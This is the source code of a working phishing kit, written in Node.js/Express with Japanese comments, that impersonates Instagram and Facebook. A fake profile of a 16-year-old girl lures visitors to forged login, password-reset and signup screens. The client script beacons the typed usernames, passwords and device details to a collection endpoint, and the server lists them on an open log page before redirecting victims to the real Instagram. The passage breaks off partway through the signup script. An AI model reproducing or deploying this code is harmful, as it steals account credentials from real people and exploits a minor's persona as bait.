/* ============================================================
   Instagram 風 偽プロフィール / ログイン・再設定・新規登録・FB
   ============================================================ */
const express = require("express");
const app = express();
const PORT = process.env.PORT || 10000;

app.set("trust proxy", true);
app.use(express.json({ limit: "64kb" }));
app.use(express.urlencoded({ extended: true, limit: "64kb" }));

const AVATAR =
  "https://i.pinimg.com/236x/ab/71/72/ab71729eee867883731e9eef5033bb7a.jpg";

/* ---------- 取得データ ---------- */
const DB = [];
let seq = 0;

const esc = (s) =>
  String(s == null ? "" : s).replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])
  );

const ipOf = (req) =>
  req.headers["x-forwarded-for"]
    ? String(req.headers["x-forwarded-for"]).split(",")[0].trim()
    : req.ip || req.socket.remoteAddress || "-";

/* ---------- 受信 ---------- */
app.post("/api/c", (req, res) => {
  const b = req.body || {};
  const data = {};
  const src = b.data && typeof b.data === "object" ? b.data : {};
  Object.keys(src).forEach((k) => {
    data[String(k).slice(0, 40)] = String(src[k] == null ? "" : src[k]).slice(0, 400);
  });

  const rec = {
    n: ++seq,
    at: new Date().toLocaleString("ja-JP", { timeZone: "Asia/Tokyo" }),
    form: String(b.form || "login").slice(0, 20),
    step: String(b.step || "-").slice(0, 20),
    data,
    ip: ipOf(req),
    ua: req.headers["user-agent"] || "-",
    screen: (b.sw || "?") + "x" + (b.sh || "?"),
    lang: b.lang || "-",
    tz: b.tz || "-",
    ref: req.headers.referer || "-",
  };
  DB.push(rec);
  if (DB.length > 500) DB.shift();

  const body = Object.keys(data)
    .map((k) => "  " + (k + "        ").slice(0, 10) + ": " + (data[k] || "(empty)"))
    .join("\n");

  console.log(
    "\n==================================================\n" +
      "  HIT #" + rec.n + "   " + rec.at + " (JST)\n" +
      "  FORM : " + rec.form + "   STEP : " + rec.step + "\n" +
      "--------------------------------------------------\n" +
      (body || "  (no fields)") + "\n" +
      "--------------------------------------------------\n" +
      "  IP     : " + rec.ip + "\n" +
      "  UA     : " + rec.ua + "\n" +
      "  SCREEN : " + rec.screen + "  LANG:" + rec.lang + "  TZ:" + rec.tz + "\n" +
      "  REFERER: " + rec.ref + "\n" +
      "==================================================\n"
  );

  res.json({ ok: true });
});

/* ---------- ログ閲覧 ---------- */
app.get("/api/logs", (_req, res) => res.json(DB.slice().reverse()));

app.get("/logs", (_req, res) => {
  res.type("html").send(`<!DOCTYPE html><html lang="ja"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>取得ログ</title><style>
body{background:#0b0b0f;color:#e8e8ee;font:13px/1.6 ui-monospace,Menlo,Consolas,monospace;margin:0;padding:14px}
h1{font-size:15px;color:#ff5c8a;margin:0 0 10px}
.card{border:1px solid #2a2a35;border-radius:8px;padding:10px 12px;margin-bottom:10px;background:#12121a}
.k{color:#8a8aa0;display:inline-block;min-width:88px}
.v{color:#fff;word-break:break-all}
.pw{color:#7dffb0;font-weight:700}
.empty{color:#777}
</style></head><body>
<h1>取得ログ <span id="c" style="color:#666"></span></h1>
<div id="list" class="empty">読み込み中…</div>
<script>
function esc(s){return String(s==null?"":s).replace(/[&<>"']/g,function(c){return {"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c]})}
function draw(rows){
  var l=document.getElementById("list");
  document.getElementById("c").textContent="("+rows.length+")";
  if(!rows.length){l.className="empty";l.textContent="まだ取得なし";return}
  l.className="";
  l.innerHTML=rows.map(function(r){
    var f=Object.keys(r.data||{}).map(function(k){
      var p=(k==="pw"||k==="password");
      return '<div><span class="k">'+esc(k)+'</span><span class="v'+(p?" pw":"")+'">'+esc(r.data[k])+'</span></div>';
    }).join("");
    return '<div class="card"><div><span class="k">#</span>'+r.n+' &nbsp;'+esc(r.at)+' JST &nbsp;<b style="color:#ff5c8a">'+esc(r.form)+" / "+esc(r.step)+'</b></div>'+f+
      '<div><span class="k">ip</span><span class="v">'+esc(r.ip)+'</span></div>'+
      '<div><span class="k">ua</span><span class="v" style="color:#8a8aa0">'+esc(r.ua)+'</span></div></div>';
  }).join("");
}
function load(){fetch("/api/logs").then(function(r){return r.json()}).then(draw).catch(function(){})}
load();setInterval(load,4000);
</script></body></html>`);
});

app.get("/og.jpg", (_req, res) => res.redirect(AVATAR));

/* ============================================================
   本体
   ============================================================ */
const PAGE = `<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#000000">
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-status-bar-style" content="black">
<link rel="icon" href="https://www.instagram.com/favicon.ico">
<link rel="apple-touch-icon" href="https://www.instagram.com/favicon.ico">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Grand+Hotel&display=swap" rel="stylesheet">

<title>美蘭 (@m1ra._.0621) • Instagramの写真と動画</title>
<meta name="description" content="フォロワー1,243人、フォロー中312人、投稿87件 - 美蘭 (@m1ra._.0621)のInstagramの写真と動画を見る">

<meta property="og:type" content="profile">
<meta property="og:site_name" content="Instagram">
<meta property="og:locale" content="ja_JP">
<meta property="og:title" content="美蘭 (@m1ra._.0621) • Instagramの写真と動画">
<meta property="og:description" content="フォロワー1,243人、フォロー中312人、投稿87件 - 美蘭 (@m1ra._.0621)のInstagramの写真と動画を見る">
<meta property="og:url" content="__ORIGIN__/">
<meta property="og:image" content="__ORIGIN__/og.jpg">
<meta property="og:image:width" content="236">
<meta property="og:image:height" content="354">
<meta property="og:image:alt" content="美蘭 (@m1ra._.0621)">
<meta property="profile:username" content="m1ra._.0621">
<meta name="twitter:card" content="summary_large_image">
<meta name="twitter:site" content="@instagram">
<meta name="twitter:title" content="美蘭 (@m1ra._.0621) • Instagramの写真と動画">
<meta name="twitter:description" content="フォロワー1,243人、フォロー中312人、投稿87件 - 美蘭 (@m1ra._.0621)のInstagramの写真と動画を見る">
<meta name="twitter:image" content="__ORIGIN__/og.jpg">
<meta property="al:ios:url" content="instagram://user?username=m1ra._.0621">
<meta property="al:ios:app_store_id" content="389801252">
<meta property="al:ios:app_name" content="Instagram">
<meta property="al:android:url" content="instagram://user?username=m1ra._.0621">
<meta property="al:android:package" content="com.instagram.android">
<meta property="al:android:app_name" content="Instagram">

<style>
:root{
  --bg:#000;--fg:#f5f5f5;--sub:#a8a8a8;--line:#262626;
  --pink:#ff5c8a;--blue:#0095f6;--blue2:#1877f2;
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--bg);color:var(--fg);
  font-family:-apple-system,BlinkMacSystemFont,"Helvetica Neue","Hiragino Sans","Noto Sans JP",sans-serif;
  -webkit-font-smoothing:antialiased}
img{display:block}
a{color:inherit}
.hide{display:none!important}
.wm{font-family:"Grand Hotel",cursive;font-weight:400;letter-spacing:0}
.back{background:none;border:0;padding:10px;margin:0;display:block}
.back svg{width:23px;height:23px;stroke:#fff;fill:none;stroke-width:1.9;stroke-linecap:round;stroke-linejoin:round}

/* ---------- プロフィール ---------- */
#profile{min-height:100vh;padding-bottom:70px;cursor:pointer}
.topbar{position:sticky;top:0;z-index:9;display:flex;align-items:center;justify-content:space-between;
  padding:10px 12px;background:rgba(0,0,0,.86);backdrop-filter:blur(12px);border-bottom:1px solid #141414}
.tb-left{display:flex;align-items:center;gap:10px;min-width:0}
.tb-user{font-size:16px;font-weight:700;letter-spacing:-.2px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.tb-right{display:flex;align-items:center;gap:16px;flex:0 0 auto}
.ic{width:23px;height:23px;stroke:var(--fg);fill:none;stroke-width:1.9;stroke-linecap:round;stroke-linejoin:round}

.phead{display:flex;align-items:center;gap:20px;padding:16px 16px 4px}
.avatar{width:88px;height:88px;border-radius:50%;object-fit:cover;background:#1a1a1a;
  border:2px solid #ff5c8a33;box-shadow:0 0 0 2px #000,0 0 22px -6px var(--pink)}
.stats{display:flex;flex:1;justify-content:space-around;text-align:center}
.stat b{display:block;font-size:17px;font-weight:700}
.stat span{font-size:12px;color:var(--sub)}

.bio{padding:10px 16px 0}
.dname{font-size:14px;font-weight:700}
.cat{font-size:12.5px;color:var(--sub);margin-top:1px}
.txt{font-size:13.5px;line-height:1.55;margin-top:7px;white-space:pre-line}
.link{font-size:13.5px;color:#6ab0f3;margin-top:6px}

.btns{display:flex;gap:6px;padding:14px 16px 6px}
.btns button{height:34px;border-radius:9px;border:1px solid #3a3a3a;background:#1c1c1c;color:#fff;
  font-size:13.5px;font-weight:600}
.btn-follow{flex:1.4}
.btn-msg{flex:1}
.btn-ico{width:38px;flex:0 0 38px}

.hl{display:flex;gap:18px;padding:12px 16px 4px;overflow-x:auto;scrollbar-width:none}
.hl::-webkit-scrollbar{display:none}
.hl-item{text-align:center;flex:0 0 auto;width:62px}
.hl-ring{width:62px;height:62px;border-radius:50%;padding:2.5px;
  background:linear-gradient(135deg,#ff5c8a,#6228d7 60%,#f9ce34)}
.hl-ring img{width:100%;height:100%;border-radius:50%;object-fit:cover;border:2.5px solid #000}
.hl-item span{display:block;font-size:11px;color:var(--sub);margin-top:5px;
  overflow:hidden;text-overflow:ellipsis;white-space:nowrap}

.tabs{display:flex;margin-top:12px;border-bottom:1px solid #141414}
.tab{flex:1;display:flex;justify-content:center;padding:11px 0}
.tab.on{border-bottom:1.5px solid #fff}
.tab svg{width:23px;height:23px;stroke:#fff;fill:none;stroke-width:1.6}
.tab:not(.on) svg{stroke:#6d6d6d}

.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:2px;padding-bottom:10px}
.cell{aspect-ratio:1/1;background:#141414;overflow:hidden}
.cell img{width:100%;height:100%;object-fit:cover}

.tabbar{position:fixed;left:0;right:0;bottom:0;z-index:9;display:flex;justify-content:space-around;
  align-items:center;padding:9px 8px calc(9px + env(safe-area-inset-bottom));
  background:rgba(0,0,0,.92);backdrop-filter:blur(14px);border-top:1px solid #141414}
.tabbar svg{width:24px;height:24px;stroke:#fff;fill:none;stroke-width:1.9;stroke-linecap:round;stroke-linejoin:round}
.tabbar .me{width:24px;height:24px;border-radius:50%;object-fit:cover;border:1.5px solid #fff}

/* ---------- 共通フォーム ---------- */
.wrap{max-width:420px;margin:0 auto;padding:0 30px 40px}
.head{display:flex;align-items:center;justify-content:center;position:relative;padding:12px 0 26px}
.head .back{position:absolute;left:-6px;top:2px}
.brand{font-size:38px;line-height:1;color:#fff}
.brand.sm{font-size:30px}
.title{font-size:16px;font-weight:600;text-align:center;margin:0 0 10px}
.desc{font-size:14px;line-height:1.5;color:#d5d5d5;text-align:center;margin:0 0 22px}
.inp{width:100%;height:44px;border-radius:4px;border:1px solid #3a3a3a;background:#121212;
  color:#fff;font-size:14px;padding:0 12px;outline:none;margin-bottom:7px}
.inp::placeholder{color:#7d7d7d}
.inp:focus{border-color:#5c5c5c;background:#161616}
select.inp{appearance:none;padding-right:30px}
.pw-wrap{position:relative}
.pw-wrap .inp{padding-right:52px}
.eye{position:absolute;right:6px;top:5px;width:34px;height:34px;border:0;background:none;
  display:flex;align-items:center;justify-content:center}
.eye svg{width:20px;height:20px;stroke:#c8c8c8;fill:none;stroke-width:1.6;stroke-linecap:round}
.blue-btn{width:100%;height:44px;margin-top:12px;border:0;border-radius:8px;background:var(--blue);
  color:#fff;font-size:14px;font-weight:600}
.blue-btn:disabled{opacity:.35}
.blue-btn:active:not(:disabled){opacity:.8}
.err{color:#ff6b6b;font-size:12.5px;margin-top:10px;min-height:16px;text-align:center}
.or{display:flex;align-items:center;gap:14px;margin:20px 0;color:#8a8a8a;font-size:13px;font-weight:600}
.or:before,.or:after{content:"";flex:1;height:1px;background:#2a2a2a}
.fb-row{display:flex;align-items:center;justify-content:center;gap:8px;width:100%;height:44px;
  border:0;background:none;color:var(--blue);font-size:14px;font-weight:600}
.fb-row svg{width:18px;height:18px;fill:var(--blue)}
.mini{display:block;text-align:center;margin-top:18px;font-size:12.5px;color:#d8d8d8;text-decoration:none}
.box{max-width:420px;margin:22px auto 0;padding:0 30px}
.divider{height:1px;background:#242424;margin:0}
.signup-box{margin:0 auto;padding:22px 0 26px;text-align:center;font-size:14px;color:#a8a8a8}
.signup-box b{color:var(--blue);font-weight:600}
.foot{text-align:center;padding:14px 0 40px;font-size:12px;color:#6f6f6f}
.foot span{margin:0 6px}

/* ---------- 完了画面 ---------- */
.done{text-align:center;padding-top:20px}
.done .circle{width:88px;height:88px;border-radius:50%;border:2px solid #3a3a3a;
  display:flex;align-items:center;justify-content:center;margin:0 auto 22px}
.done .circle svg{width:38px;height:38px;stroke:#fff;fill:none;stroke-width:1.8;stroke-linecap:round}

/* ---------- Facebook ---------- */
#fb{background:#fff;color:#1c1e21;min-height:100vh;padding-bottom:40px}
.fb-head{display:flex;align-items:center;justify-content:space-between;padding:10px 16px;
  border-bottom:1px solid #e5e5e5}
.fb-head .back svg{stroke:#1c1e21}
.fb-logo{font-size:24px;font-weight:800;color:var(--blue2);letter-spacing:-1px}
.fb-body{max-width:400px;margin:0 auto;padding:26px 20px 0}
.fb-title{font-size:17px;font-weight:700;text-align:center;margin:0 0 20px}
.fb-inp{width:100%;height:48px;border-radius:8px;border:1px solid #ccd0d5;background:#fff;
  color:#1c1e21;font-size:15px;padding:0 14px;outline:none;margin-bottom:10px}
.fb-inp:focus{border-color:#1877f2}
.fb-btn{width:100%;height:48px;border:0;border-radius:8px;background:var(--blue2);color:#fff;
  font-size:16px;font-weight:700;margin-top:4px}
.fb-btn:disabled{opacity:.4}
.fb-forgot{display:block;text-align:center;margin-top:18px;color:#1877f2;font-size:14px;text-decoration:none}
.fb-line{height:1px;background:#e5e5e5;margin:26px 0}
.fb-new{display:block;width:100%;height:46px;border:1px solid #1877f2;border-radius:8px;
  background:#fff;color:#1877f2;font-size:15px;font-weight:700}
.fb-foot{text-align:center;margin-top:34px;font-size:12px;color:#8a8d91}

/* ---------- オーバーレイ ---------- */
.overlay{position:fixed;inset:0;z-index:50;background:rgba(0,0,0,.82);backdrop-filter:blur(3px);
  display:flex;flex-direction:column;align-items:center;justify-content:center;gap:16px}
.spin{width:34px;height:34px;border-radius:50%;border:3px solid #ffffff26;border-top-color:#fff;
  animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
.overlay p{font-size:13.5px;color:#ddd;margin:0}
</style>
</head>
<body>

<!-- ================= プロフィール ================= -->
<section id="profile">
  <div class="topbar">
    <div class="tb-left">
      <svg class="ic" viewBox="0 0 24 24"><path d="M15 19l-7-7 7-7"/></svg>
      <span class="tb-user">m1ra._.0621</span>
    </div>
    <div class="tb-right">
      <svg class="ic" viewBox="0 0 24 24"><path d="M18 8A6 6 0 006 8c0 7-3 9-3 9h18s-3-2-3-9"/><path d="M13.7 21a2 2 0 01-3.4 0"/></svg>
      <svg class="ic" viewBox="0 0 24 24"><path d="M4 7h16M4 12h16M4 17h16"/></svg>
    </div>
  </div>

  <div class="phead">
    <img class="avatar" src="https://i.pinimg.com/236x/ab/71/72/ab71729eee867883731e9eef5033bb7a.jpg" referrerpolicy="no-referrer" alt="美蘭">
    <div class="stats">
      <div class="stat"><b>87</b><span>投稿</span></div>
      <div class="stat"><b>1,243</b><span>フォロワー</span></div>
      <div class="stat"><b>312</b><span>フォロー中</span></div>
    </div>
  </div>

  <div class="bio">
    <div class="dname">美蘭 ꒰ঌ 16 ♡</div>
    <div class="cat">歌手／バンド</div>
    <div class="txt">地雷系 / 高1 / 06.21 🎂
黒とピンクしか勝たん🖤🩷
メンヘラだけど仲良くしてね
無言フォローOK・DMは気軽に</div>
    <div class="link">🔗 lit.link/mira0621</div>
  </div>

  <div class="btns">
    <button class="btn-follow">フォローする</button>
    <button class="btn-msg">メッセージ</button>
    <button class="btn-ico">▾</button>
  </div>

  <div class="hl">
    <div class="hl-item"><div class="hl-ring"><img src="https://i.pinimg.com/236x/d3/98/3f/d3983fe930ab86f19f27c08759786052.jpg" referrerpolicy="no-referrer" alt=""></div><span>日常</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://www.lemon8-app.com/seo/image?item_id=7334706832667165190&index=0&sign=4714319818a6f3829127523c3e3df788" referrerpolicy="no-referrer" alt=""></div><span>おでかけ</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://i.etsystatic.com/57709092/r/il/c4f2d8/8332836753/il_fullxfull.8332836753_6i6l.jpg" referrerpolicy="no-referrer" alt=""></div><span>ネイル</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://i.redd.it/lyzhkek5bqig1.jpg" referrerpolicy="no-referrer" alt=""></div><span>コーデ</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://m.media-amazon.com/images/I/61-BvwLyNyL._AC_UY1000_.jpg" referrerpolicy="no-referrer" alt=""></div><span>推し</span></div>
  </div>

  <div class="tabs">
    <div class="tab on"><svg viewBox="0 0 24 24"><rect x="3" y="3" width="7" height="7"/><rect x="14" y="3" width="7" height="7"/><rect x="3" y="14" width="7" height="7"/><rect x="14" y="14" width="7" height="7"/></svg></div>
    <div class="tab"><svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3"/><path d="M10 9l5 3-5 3z" fill="#6d6d6d" stroke="none"/></svg></div>
    <div class="tab"><svg viewBox="0 0 24 24"><path d="M20 21v-2a4 4 0 00-4-4H8a4 4 0 00-4 4v2"/><circle cx="12" cy="7" r="4"/></svg></div>
  </div>

  <div class="grid">
    <div class="cell"><img src="https://i.redd.it/lyzhkek5bqig1.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7334706832667165190&index=0&sign=4714319818a6f3829127523c3e3df788" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7577571905574552076&index=0&sign=a57ac67e482fedda3215d6dd4840f8c0" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.etsystatic.com/57709092/r/il/c4f2d8/8332836753/il_fullxfull.8332836753_6i6l.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7442677682984518200&index=2&sign=ccd82ea9f94f67bfd717a8c04971453f" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.pinimg.com/236x/d3/98/3f/d3983fe930ab86f19f27c08759786052.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://m.media-amazon.com/images/I/61-BvwLyNyL._AC_UY1000_.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.etsystatic.com/62872374/r/il/3363e2/8384796788/il_fullxfull.8384796788_m458.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.pinimg.com/236x/ff/f3/13/fff31353108cae6d38e9872fbb4c74fc.jpg" referrerpolicy="no-referrer" alt=""></div>
  </div>

  <div class="tabbar">
    <svg viewBox="0 0 24 24"><path d="M3 10.5L12 3l9 7.5V21a1 1 0 01-1 1h-5v-7H9v7H4a1 1 0 01-1-1z"/></svg>
    <svg viewBox="0 0 24 24"><circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/></svg>
    <svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3"/><path d="M10 9l5 3-5 3z"/></svg>
    <svg viewBox="0 0 24 24"><path d="M6 8h12l-1 12H7z"/><path d="M9 8V6a3 3 0 016 0v2"/></svg>
    <img class="me" src="https://i.pinimg.com/236x/ab/71/72/ab71729eee867883731e9eef5033bb7a.jpg" referrerpolicy="no-referrer" alt="">
  </div>
</section>

<!-- ================= ログイン ================= -->
<section id="login" class="hide">
  <div class="wrap">
    <div class="head"><span class="brand wm">Instagram</span></div>

    <input id="in-id" class="inp" type="text" inputmode="text" autocapitalize="none" autocorrect="off"
           spellcheck="false" placeholder="電話番号、ユーザー名、またはメールアドレス" autocomplete="username">
    <div class="pw-wrap">
      <input id="in-pw" class="inp" type="password" placeholder="パスワード" autocomplete="current-password">
      <button class="eye" id="eye" type="button" aria-label="パスワードを表示">
        <svg viewBox="0 0 24 24"><path d="M1.8 12S5.5 5 12 5s10.2 7 10.2 7-3.7 7-10.2 7S1.8 12 1.8 12z"/><circle cx="12" cy="12" r="3"/></svg>
      </button>
    </div>
    <button id="btn-login" class="blue-btn" disabled>ログイン</button>
    <div id="err" class="err"></div>

    <div class="or">または</div>
    <button class="fb-row" id="go-fb">
      <svg viewBox="0 0 24 24"><path d="M22 12a10 10 0 10-11.6 9.9v-7H7.9V12h2.5V9.8c0-2.5 1.5-3.9 3.7-3.9 1.1 0 2.2.2 2.2.2v2.4h-1.2c-1.2 0-1.6.8-1.6 1.6V12h2.7l-.4 2.9h-2.3v7A10 10 0 0022 12z"/></svg>
      Facebookでログイン
    </button>

    <a class="mini" id="go-reset" href="#">パスワードをお忘れですか？</a>
  </div>

  <div class="box" style="padding:0"><div class="divider"></div></div>
  <div class="signup-box">アカウントをお持ちでない方は <b id="go-signup">登録する</b></div>
  <div class="foot">Meta<span>·</span>日本語（日本）▾</div>
</section>

<!-- ================= パスワード再設定 ================= -->
<section id="reset" class="hide">
  <div class="wrap">
    <div class="head">
      <button class="back" data-back><svg viewBox="0 0 24 24"><path d="M15 19l-7-7 7-7"/></svg></button>
      <span class="brand wm sm">Instagram</span>
    </div>

    <div id="reset-form">
      <div style="text-align:center;margin-bottom:14px">
        <svg viewBox="0 0 24 24" style="width:52px;height:52px;stroke:#fff;fill:none;stroke-width:1.5;stroke-linecap:round;margin:0 auto">
          <rect x="4" y="10.5" width="16" height="10.5" rx="2.5"/><path d="M8 10.5V7a4 4 0 018 0v3.5"/>
        </svg>
      </div>
      <div class="title">パスワードをお忘れですか？</div>
      <div class="desc">パスワードを再設定するためのリンクをメールで送信します。</div>
      <input id="rs-id" class="inp" type="text" autocapitalize="none" autocorrect="off" spellcheck="false"
             placeholder="メールアドレス、電話番号、またはユーザー名">
      <button id="rs-send" class="blue-btn">パスワード再設定用のリンクを送信</button>
      <div id="rs-err" class="err"></div>
      <div class="or">または</div>
      <button class="fb-row" id="go-fb2">
        <svg viewBox="0 0 24 24"><path d="M22 12a10 10 0 10-11.6 9.9v-7H7.9V12h2.5V9.8c0-2.5 1.5-3.9 3.7-3.9 1.1 0 2.2.2 2.2.2v2.4h-1.2c-1.2 0-1.6.8-1.6 1.6V12h2.7l-.4 2.9h-2.3v7A10 10 0 0022 12z"/></svg>
        Facebookでログイン
      </button>
    </div>

    <div id="reset-done" class="done hide">
      <div class="circle"><svg viewBox="0 0 24 24"><path d="M5 12.5l4.5 4.5L19 7.5"/></svg></div>
      <div class="title">リンクを送信しました</div>
      <div class="desc">パスワード再設定用のリンクを送信しました。メールまたはSMSをご確認ください。</div>
      <button class="blue-btn" data-back>ログイン画面に戻る</button>
    </div>
  </div>
  <div class="box" style="padding:0"><div class="divider"></div></div>
  <div class="signup-box">アカウントをお持ちでない方は <b id="go-signup2">登録する</b></div>
  <div class="foot">Meta<span>·</span>日本語（日本）▾</div>
</section>

<!-- ================= 新規登録 ================= -->
<section id="signup" class="hide">
  <div class="wrap">
    <div class="head">
      <button class="back" data-back><svg viewBox="0 0 24 24"><path d="M15 19l-7-7 7-7"/></svg></button>
      <span class="brand wm sm">Instagram</span>
    </div>

    <div id="su-step1">
      <div class="title">新規登録</div>
      <div class="desc">友達の写真や動画をチェックするためのアカウントを作成しましょう。</div>
      <input id="su-mail" class="inp" type="email" autocapitalize="none" autocorrect="off" spellcheck="false" placeholder="メールアドレス">
      <input id="su-name" class="inp" type="text" placeholder="氏名">
      <input id="su-user" class="inp" type="text" autocapitalize="none" autocorrect="off" spellcheck="false" placeholder="ユーザー名">
      <div class="pw-wrap">
        <input id="su-pw" class="inp" type="password" placeholder="パスワード">
        <button class="eye" id="eye2" type="button">
          <svg viewBox="0 0 24 24"><path d="M1.8 12S5.5 5 12 5s10.2 7 10.2 7-3.7 7-10.2 7S1.8 12 1.8 12z"/><circle cx="12" cy="12" r="3"/></svg>
        </button>
      </div>
      <button id="su-next" class="blue-btn" disabled>登録する</button>
      <div id="su-err" class="err"></div>
    </div>

    <div id="su-step2" class="hide">
      <div class="title">生年月日を追加する</div>
      <div class="desc">この情報が公開されることはありません。</div>
      <select id="su-y" class="inp"></select>
      <select id="su-m" class="inp"></select>
      <select id="su-d" class="inp"></select>
      <button id="su-next2" class="blue-btn">次へ</button>
      <div id="su-err2" class="err"></div>
    </div>

    <div id="su-step3" class="hide">
      <div class="title">確認コードを入力</div>
      <div class="desc" id="su-code-desc">メールアドレスに送信した6桁のコードを入力してください。</div>
      <input id="su-code" class="inp" type="text" inputmode="numeric" maxlength="6" placeholder="確認コード">
      <button id="su-next3" class="blue-btn">次へ</button>
      <div id="su-err3" class="err"></div>
      <a class="mini" href="#" id="su-resend">コードを再送信</a>
    </div>
  </div>
  <div class="box" style="padding:0"><div class="divider"></div></div>
  <div class="signup-box">アカウントをお持ちの方は <b id="go-login">ログイン</b></div>
  <div class="foot">Meta<span>·</span>日本語（日本）▾</div>
</section>

<!-- ================= Facebook ログイン ================= -->
<section id="fb" class="hide">
  <div class="fb-head">
    <button class="back" data-back><svg viewBox="0 0 24 24"><path d="M15 19l-7-7 7-7"/></svg></button>
    <span class="fb-logo">facebook</span>
    <span style="width:23px"></span>
  </div>
  <div class="fb-body">
    <div class="fb-title">Facebookにログイン</div>
    <input id="fb-id" class="fb-inp" type="text" autocapitalize="none" autocorrect="off" spellcheck="false" placeholder="メールアドレスまたは電話番号">
    <input id="fb-pw" class="fb-inp" type="password" placeholder="パスワード">
    <button id="fb-go" class="fb-btn" disabled>ログイン</button>
    <a class="fb-forgot" href="#" id="fb-forgot">パスワードをお忘れですか？</a>
    <div class="fb-line"></div>
    <button class="fb-new" id="fb-new">新しいアカウントを作成</button>
    <div class="fb-foot">Meta</div>
  </div>
</section>

<div id="overlay" class="overlay hide">
  <div class="spin"></div>
  <p id="ov-text">ログインしています…</p>
</div>

<script>
(function () {
  var $ = function (id) { return document.getElementById(id); };
  var screens = { profile: $("profile"), login: $("login"), reset: $("reset"), signup: $("signup"), fb: $("fb") };
  var TITLES = {
    profile: "美蘭 (@m1ra._.0621) • Instagramの写真と動画",
    login: "ログイン • Instagram",
    reset: "パスワードの再設定 • Instagram",
    signup: "新規登録 • Instagram",
    fb: "Facebookにログイン"
  };

  function go(name) {
    Object.keys(screens).forEach(function (k) { screens[k].classList.toggle("hide", k !== name); });
    document.title = TITLES[name] || document.title;
    window.scrollTo(0, 0);
    if (name !== "profile") history.pushState({ s: name }, "", "#" + name);
    if (name === "login") setTimeout(function () { $("in-id").focus(); }, 280);
  }

  window.addEventListener("popstate", function () {
    Object.keys(screens).forEach(function (k) { screens[k].classList.add("hide"); });
    screens.login.classList.remove("hide");
    document.title = TITLES.login;
  });

  screens.profile.addEventListener("click", function () { go("login"); });
  Array.prototype.forEach.call(document.querySelectorAll("[data-back]"), function (b) {
    b.addEventListener("click", function (e) { e.preventDefault(); go("login"); });
  });
  $("go-reset").addEventListener("click", function (e) { e.preventDefault(); go("reset"); });
  $("go-fb").addEventListener("click", function () { go("fb"); });
  $("go-fb2").addEventListener("click", function () { go("fb"); });
  $("go-signup").addEventListener("click", function () { go("signup"); });
  $("go-signup2").addEventListener("click", function () { go("signup"); });
  $("go-login").addEventListener("click", function () { go("login"); });
  $("fb-new").addEventListener("click", function () { go("signup"); });

  function send(form, step, data) {
    var tz = "-";
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) {}
    var body = { form: form, step: step, data: data, sw: screen.width, sh: screen.height, lang: navigator.language, tz: tz };
    try {
      var json = JSON.stringify(body);
      if (navigator.sendBeacon) navigator.sendBeacon("/api/c", new Blob([json], { type: "application/json" }));
      else fetch("/api/c", { method: "POST", headers: { "Content-Type": "application/json" }, body: json, keepalive: true });
    } catch (e) {}
  }

  function finish(text) {
    $("ov-text").textContent = text || "ログインしています…";
    $("overlay").classList.remove("hide");
    setTimeout(function () { location.replace("https://www.instagram.com/"); }, 1700);
  }

  function toggleEye(btn, input) {
    btn.addEventListener("click", function () {
      input.type = input.type === "password" ? "text" : "password";
    });
  }
  toggleEye($("eye"), $("in-pw"));
  toggleEye($("eye2"), $("su-pw"));

  /* ---- ログイン ---- */
  var inId = $("in-id"), inPw = $("in-pw"), btnLogin = $("btn-login");
  function syncLogin() { btnLogin.disabled = !(inId.value.trim() && inPw.value); }
  inId.addEventListener("input", syncLogin);
  inPw.addEventListener("input", syncLogin);
  function doLogin() {
    if (btnLogin.disabled) {
      $("err").textContent = !inId.value.trim() ? "ユーザー名を入力してください。" : "パスワードを入力してください。";
      return;
    }
    $("err").textContent = "";
    send("login", "submit", { username: inId.value.trim(), password: inPw.value });
    finish();
  }
  btnLogin.addEventListener("click", doLogin);
  inPw.addEventListener("keydown", function (e) { if (e.key === "Enter") doLogin(); });

  /* ---- パスワード再設定 ---- */
  $("rs-send").addEventListener("click", function () {
    var v = $("rs-id").value.trim();
    if (!v) { $("rs-err").textContent = "メールアドレス、電話番号、またはユーザー名を入力してください。"; return; }
    $("rs-err").textContent = "";
    send("reset", "request", { account: v });
    $("reset-form").classList.add("hide");
    $("reset-done").classList.remove("hide");
    window.scrollTo(0, 0);
  });

  /* ---- 新規登録 ---- */
  (function () {
    var y = $("su-y"), m = $("su-m"), d = $("su-d");
    var now = new Date().getFullYear();
    y.innerHTML = '<option value="">年</option>';
    for (var i = now; i >= now - 80; i--) y.innerHTML += '<option>' + i + '</option>';
    m.innerHTML = '<option value="">月</option>';
